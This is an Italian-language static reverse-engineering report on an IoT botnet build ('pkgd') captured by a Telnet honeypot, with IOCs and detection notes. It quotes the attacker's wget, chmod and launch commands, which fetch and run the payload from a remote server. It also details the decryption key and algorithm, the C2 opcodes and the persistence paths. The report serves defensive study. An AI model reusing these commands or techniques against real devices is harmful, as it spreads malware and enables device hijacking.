# STD000 v5 (`pkgd`): analisi statica e reverse engineering

Cattura: `2026-12-08 15:07 UTC`, honeypot Telnet. Solo analisi statica (Ghidra 11.4.3 e script di decodifica): **nessun campione è stato eseguito** e non è stata aperta alcuna connessione verso l'infrastruttura dell'operatore (solo risoluzioni DNS).

## 1. Sintesi

| | |
|---|---|
| Famiglia | STD000, quinta build: ora si chiama `pkgd` |
| Funzioni | DDoS, shell remota, auto-aggiornamento, miner RandomX, scanner Telnet |
| **C2 v5** | `ordercatgo.duckdns[.]org:443/tcp` → `196.251.69[.]197` |
| **C2 v1–v4** (decifrato ora) | `swissnet711911[.]top` → `195.178.110[.]90` |
| Server payload | `hxxp://77.239.124[.]124:8085/pkgd.<arch>` |
| Risoluzione DNS | DNS-over-TLS (`853/tcp`) verso `9.9.9.9`, `1.1.1.1`, `8.8.8.8`, `8.8.4.4` |
| Tag di campagna | `TelnetAxisV2` |

La porta 443 non è HTTPS: sopra TCP viaggia un protocollo proprio, cifrato.

## 2. Campioni

| File | Architettura | Byte | SHA-256 |
|---|---|---|---|
| `pkgd_armv7l_v5_425eadfe.elf` | ARMv7l | 321024 | `425eadfede74358f4b404cedb70edb8f4b601a1c3d4f9d47f3d67e302139a5ba` |
| `pkgd_armv4l_v5_1d8d80ac.elf` | ARMv4l | 234988 | `1d8d80accf29bcdeebfa93cb0aece6a4f6196c22dcbad473c292d9b3d9245d5e` |

ELF statici PIE, senza simboli. L'analisi del codice è sulla build ARMv7l; sulla ARMv4l è stato verificato che il blob C2 è identico (offset file `0x3481c`).

Perché è STD000: stesso server payload, stessa chiave a 32 byte, stesso cifrario di stringhe (costanti `0x85ebca6b`, `0x846ca68b`, `0x5b144177`), stesso formato del blob C2.

## 3. Catena d'infezione osservata

1. `15:07:16` login Telnet `telnetadmin` / `telnetadmin` da `77.239.124[.]124`.
2. Ricognizione: `uname -a`, `ps`, `cat /proc/cpuinfo`.
3. Ricerca di una cartella scrivibile: crea `.olprobe` in molti percorsi (`/tmp`, `/dev`, `/mnt/mtd`, `/data`, `/home/hik`, `/home/app`, `/cache`, `/mnt/udisk`…), con marcatori `echo "_dNN…__"` per separare le risposte.
4. `wget -O <dir>/pkgd.armv7l …`, `chmod 777`, poi:
   `cd <dir>; (./pkgd.armv7l TelnetAxisV2 > <dir>/.ol.log 2>&1; echo RC:$? >> <dir>/.ol.log) &`
5. Verifica: legge `.ol.log` e più volte `cat /proc/[0-9]*/comm`.
6. Non trovando il processo, cancella il file e riprova con ARMv4l e con altre cartelle (`/tmp`, `/var/tmp`, `/dev/shm`, …).

**Anti-sandbox:** senza argomento il programma stampa `No instructions given.` ed esce. L'argomento viene copiato e poi azzerato in memoria, così non compare in `ps`.

## 4. Cifratura

### 4.1 Cifrario principale
- Chiave a 32 byte costruita byte per byte nel codice (`0x1b87c`):
  `c96f232928ba85a927ac2416fea8cb10a92ed27da148ee52a5dee17152c696e5`
- **Variante di ChaCha20** (`0x1b978`): costanti e numero di round standard, ma i quarter-round mescolano parole di colonne diverse. Le librerie standard non decifrano.
- Tag di 16 byte (`0x1c678`) in stile Poly1305. La costruzione standard non lo riproduce: **non è stata ricostruita**.
- Per il dominio C2: nonce zero, contatore zero.

| Build | Blob (`u16 lunghezza` + testo cifrato + tag) | Dominio |
|---|---|---|
| v5 | `001654d4139cb49100f2219d0665238c0c68853b8e40e59674722e85a96fa0a883fb3b7aee39211f` | `ordercatgo.duckdns[.]org` |
| v1–v4 | `001248d11e8ab59c04f271c3193867de4978843897bd2c5e1fac85473617edb7df2205b9` | `swissnet711911[.]top` |

### 4.2 Stringhe
Per il byte `i`, con `s = seed + i·0x85ebca6b`:

```
x  = s + 0x5b144177
t2 = (x + (x >> 13)) * 0x846ca68b
t  = (s + (s >> 13)) * 0x846ca68b
k  = (t2 + (t2 >> 17)) & 7
p  = ror8(c, k) - (t + (t >> 17))        (mod 256)
```

Ogni blocco ha il proprio seed e contiene più stringhe separate da byte nulli. Risultato in [`modules/v5/stringhe_decifrate.txt`](modules/v5/stringhe_decifrate.txt); strumento in [`modules/v5/decifra_pkgd.c`](modules/v5/decifra_pkgd.c).

## 5. Protocollo C2

**Connessione:** TCP 443. Il dominio è risolto via DNS-over-TLS e ri-risolto periodicamente (intervallo di 60 secondi).

**Pacchetto cifrato (nei due sensi):** `u16 BE lunghezza` · `nonce 12 byte` · `testo cifrato` · `tag 16 byte`. Il nonce viene da `/dev/urandom`, con un generatore lineare di riserva. La chiave è fissa e uguale per tutti: **il traffico catturato di qualunque bot è decifrabile**.

**Primo messaggio del bot:** formato `%s %s %d %ld %ld %d %s`:
architettura (`armv7l`) · tag (`TelnetAxisV2`) · root (0/1) · RAM in MB · un secondo valore in MB (da `statfs`, spazio su disco) · numero di CPU · modello CPU.

**Comando dal server:** `opcode (1)` · `u16` · `IPv4 (4)` · `u16` · `u16` · `u16` · `u16 numero opzioni` (max 19, 3 byte ciascuna: id + valore) · `u16 lunghezza` + dati (max 4096) · `u16 lunghezza` + extra (max 256).

## 6. Comandi

| Opcode | Azione | Certezza |
|---|---|---|
| `0x01` | ping: risponde `P` + flag root | alta |
| `0x02` | nessuna operazione | alta |
| `0x03` | ferma tutti gli attacchi | alta |
| `0x04` | riavvia sé stesso (reinstalla la persistenza e si rilancia) | media |
| `0x05` | imposta un indirizzo IPv4 usato dai motori d'attacco | media |
| `0x10` | flood UDP (socket datagram) | alta |
| `0x11` | flood a pacchetti grezzi, intestazioni di 28 byte (UDP o ICMP) | media |
| `0x12` | flood su connessioni TLS | media |
| `0x13` | flood TCP a pacchetti grezzi (40 byte di intestazioni) | alta |
| `0x14` | secondo flood a pacchetti grezzi, intestazioni di 28 byte | media |
| `0x15`–`0x16` | flood applicativi; `0x16` risolve un nome host | media |
| `0x17` | flood su TCP con `TCP_NODELAY` | media |
| `0x18`, `0x1d` | avvio di un motore multi-thread verso IP e porta | bassa |
| `0x1e` | arresto di quel motore | media |
| `0x19` | esegue un comando di shell | alta |
| `0x1a` | aggiornamento da URL `http://` | alta |
| `0x1f` | **avvia il miner** | alta |
| `0x21` | ferma il miner | alta |
| `0x22` | apre una shell interattiva (`/dev/ptmx`) | alta |
| `0x24` | invia input alla shell (`Ctrl-C`, `Ctrl-\` diventano segnali) | alta |
| `0x25` | chiude la shell | alta |
| `0x26` | invia un segnale alla shell | media |

## 7. Miner

- RandomX integrato, protocollo Stratum JSON-RPC (`login` / `submit`, campi `job_id`, `blob`, `target`, `seed_hash`).
- **Pool e wallet non sono nel binario**: arrivano dal C2 con il comando `0x1f` (IP, porta, login fino a 127 caratteri; password predefinita `x`).
- Parte solo con **più di circa 400 MB di memoria libera**; thread = CPU × percentuale (predefinita 50%, massimo 64). Su gran parte delle telecamere resta spento.

## 8. Persistenza e difesa

- **Avvio:** `/etc/inittab` (`::respawn:`), `/etc/profile.d`, `/etc/cron.d`, `/etc/crontab` (`*/10 * * * *`), `/etc/periodic/15min`, `/etc/rc*.d` (`S99…`), `/etc/network/if-up.d`, `/etc/ppp/ip-up.d`, `/etc/hotplug.d/{block,usb,tty}`, `/etc/udev/rules.d` (`99-*.rules`), `/etc/mdev.conf`, `.bashrc`.
- **Specifici per DVR e telecamere:** `/mnt/mtd/ipc_start.sh`, `/mnt/mtd/Config/Scripts/start.sh`, `/mnt/mtdblock/auto.sh`, `/mnt/mtd/Config/user.lua` (`os.execute`), `/etc/init.d/S90app`.
- **Sopravvivenza:** `oom_score_adj`, file `.wdt` in `/dev`, `/tmp`, `/var/tmp`, `/data/local/tmp`, `/mnt/mtd`; nome che imita `[kworker/`.
- **Watchdog hardware:** gestisce `/dev/watchdog*` e `/dev/wdt*`, cerca `watchdogd`, `wdtd`, `wdtctl`.
- **Blocco del riavvio:** prende di mira `reboot`, `shutdown`, `poweroff`, `halt` (anche in `/system/bin`, Android) e processi come `svc.micom`, `dvrdvs`, `upgrade`.
- **Processi concorrenti:** controlla `wget`, `curl`, `tftp`, `ftpget`, `sh`, `ash`, `busybox`.
- **Prestazioni di rete:** modifica `somaxconn`, `ip_local_port_range`, `tcp_tw_reuse`, `file-max`, `nr_open`.

## 9. Scanner Telnet

Riconosce i prompt (`login:`, `password`, `$`, `#`, `>`) e gli errori. **Scarta i server veri e gli honeypot Linux**: cerca i banner di Debian e Ubuntu (`comes with absolutely no warranty`, `-bash:`), che un dispositivo embedded non mostra. La lista delle credenziali **non è stata recuperata**.

## 10. IOC

| Tipo | Indicatore | Ruolo |
|---|---|---|
| dominio | `ordercatgo.duckdns[.]org` | C2 v5 |
| IPv4 | `196.251.69[.]197` | C2 v5 (AS219509, PrivateSector LLC) |
| dominio | `swissnet711911[.]top` | C2 v1–v4 |
| IPv4 | `195.178.110[.]90` | C2 v1–v4 (AS48090, Techoff SRV Limited) |
| IPv4 | `77.239.124[.]124` | payload `:8085` e attaccante Telnet (AS198364) |

Risoluzioni al `2026-12-08`: possono cambiare.

**Rilevamento di rete:** un dispositivo IoT che apre connessioni DNS-over-TLS (`853/tcp`) e poi parla in modo non TLS sulla `443/tcp`. Regola per i file: [`../yara/std000_pkgd.yar`](../../../../yara/std000_pkgd.yar).

## 11. Correlazioni (indizi, non prove)

- `195.178.110[.]90` è nella stessa /24 di `195.178.110[.]204`, sorgente della campagna `02_Mirai_HTTP_Stager`.
- `77.239.124[.]124` è nella stessa /24 di `77.239.124[.]166`, C2 della campagna Wowowcow.

## 12. Limiti

- Tag del cifrario non ricostruito.
- Funzione degli opcode a certezza media o bassa da confermare.
- Lista credenziali dello scanner non recuperata; alcuni blocchi di stringhe possono mancare.
- Nessun confronto funzionale completo tra v4 e v5.
- Build ARMv4l non decompilata funzione per funzione (il dump grezzo è in `decompiled/v5/`).

## 13. Codice ripulito (`modules/v5/`)

Solo funzioni del malware, senza librerie né avvisi del decompilatore, con nomi assegnati in analisi: `01_cifratura.c`, `02_c2_protocollo.c`, `03_comandi.c`, `04_attacchi.c`, `05_shell_e_update.c`, `06_persistenza_watchdog.c`, `07_miner_e_scanner.c`. È pseudocodice: non si compila.
